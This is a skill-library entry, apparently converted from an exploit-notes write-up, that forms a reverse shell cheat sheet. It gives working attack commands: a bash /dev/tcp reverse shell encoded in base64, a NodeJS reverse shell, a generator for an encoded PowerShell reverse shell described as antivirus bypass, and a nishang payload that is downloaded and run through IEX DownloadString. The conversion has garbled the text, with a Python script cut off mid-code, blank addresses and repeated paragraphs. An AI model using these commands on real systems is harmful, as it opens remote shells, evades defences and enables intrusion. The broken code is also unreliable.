---
id: challenge-reverse-shell-cheat-sheet-9d1bd1
name: reverse shell cheat sheet
description: First of all, we need to start a listener in local machine to get an incoming connection.
category: pwn
triggers: [reverse shell cheat sheet, heap_exploitation, unknown, reverse, shell, cheat, sheet]
tools: [netcat, python, file, cyberchef]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-e43524e11fc4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# reverse shell cheat sheet

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-e43524e11fc4.json` (`TECH-5F9FBD0E523E4484`)
**Source validation:** `imported`

## When to use

- reverse shell cheat sheet
- heap_exploitation
- Unknown

## Steps

### 1. Setup Listener

First of all, we need to start a listener in local machine to get an incoming connection.

```bash
nc -lvnp 4444

# For more elegant shell, use `rlwrap`.
# https://github.com/hanslub42/rlwrap
rlwrap nc -lvnp 4444
```

### 2. with Base64

Execute the following commands in target machine.

```bash
echo "bash -i >& /dev/tcp/{target_ip}/4444 0>&1" | base64
echo  | base64 -d | bash
```

### 3. NodeJS

Reference: https://medium.com/dont-code-me-on-that/bunch-of-shells-nodejs-cdd6eb740f73

```bash
node -e '(function(){ var net = require("net"), cp = require("child_process"), sh = cp.spawn("/bin/sh", []); var client = new net.Socket(); client.connect(4444, "{target_ip}", function(){ client.pipe(sh.stdin); sh.stdout.pipe(client); sh.stderr.pipe(client); }); return /a/;})();'
```

### 4. Bypass AV (Antivirus)

powercat Nim Reverse Shell Custom Python Script Then execute it and write to a file. Start a listener for receiving incoming requests. Specify the port which was given the previous command. After that, upload shell.bat to target website.

```python
#!/usr/bin/env python
import base64
import sys

if len(sys.argv) &1 | Out-String );
    $sb = ([text.encoding]::ASCII).GetBytes($sb + 'ps> ');
    $s.Write($sb,0,$sb.Length);
    $s.Flush()
};
$c.Close()
""" % (sys.argv[1], sys.argv[2])

byte = payload.encode('utf-16-le')
b64 = base64.b64encode(byte)
print("powershell -exec bypass -enc %s" % b64.decode())
```

### 5. Bypass AV (Antivirus) (command 2)

powercat Nim Reverse Shell Custom Python Script Then execute it and write to a file. Start a listener for receiving incoming requests. Specify the port which was given the previous command. After that, upload shell.bat to target website.

```python
# we can specify arbitrary file format for Windows such as .bat, .cmd, etc.
python3 generate.py   > shell.bat
```

### 6. Bypass AV (Antivirus) (command 3)

powercat Nim Reverse Shell Custom Python Script Then execute it and write to a file. Start a listener for receiving incoming requests. Specify the port which was given the previous command. After that, upload shell.bat to target website.

```python
nc -lvnp
```

### 7. 1. Preparing the Payload in Your Local Machine

First off, copy the payload to the current working directory. Add the following code to the final line in the payload (shell.ps1).

```bash
cp /usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1 ./shell.ps1
mv Invoke-PowerShellTcp.ps1 shell.ps1
```

### 8. 1. Preparing the Payload in Your Local Machine (command 2)

First off, copy the payload to the current working directory. Add the following code to the final line in the payload (shell.ps1).

```bash
Invoke-PowerShellTcp -Reverse  -IPAddress  -Port 4444
```

### 9. 2. Opening Wev Server in Your Local Machine

To download the payload and execute the reverse shell in the target machine, open the web server in your local machine.

```bash
python3 -m http.server 8000
```

### 10. 3. Start a Listener

And start a listener for receiving incoming requests in our local machine.

```bash
nc -lvnp 4444
```

### 11. 4. Download the Payload and Executing Reverse Shell

In the target machine, download the local-hosted payload and run reverse shell.

```bash
cmd /c powershell IEX (New-Object Net.WebClient).DownloadString('http://:8000/shell.ps1')
```

## Placeholders to review

`IEX`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
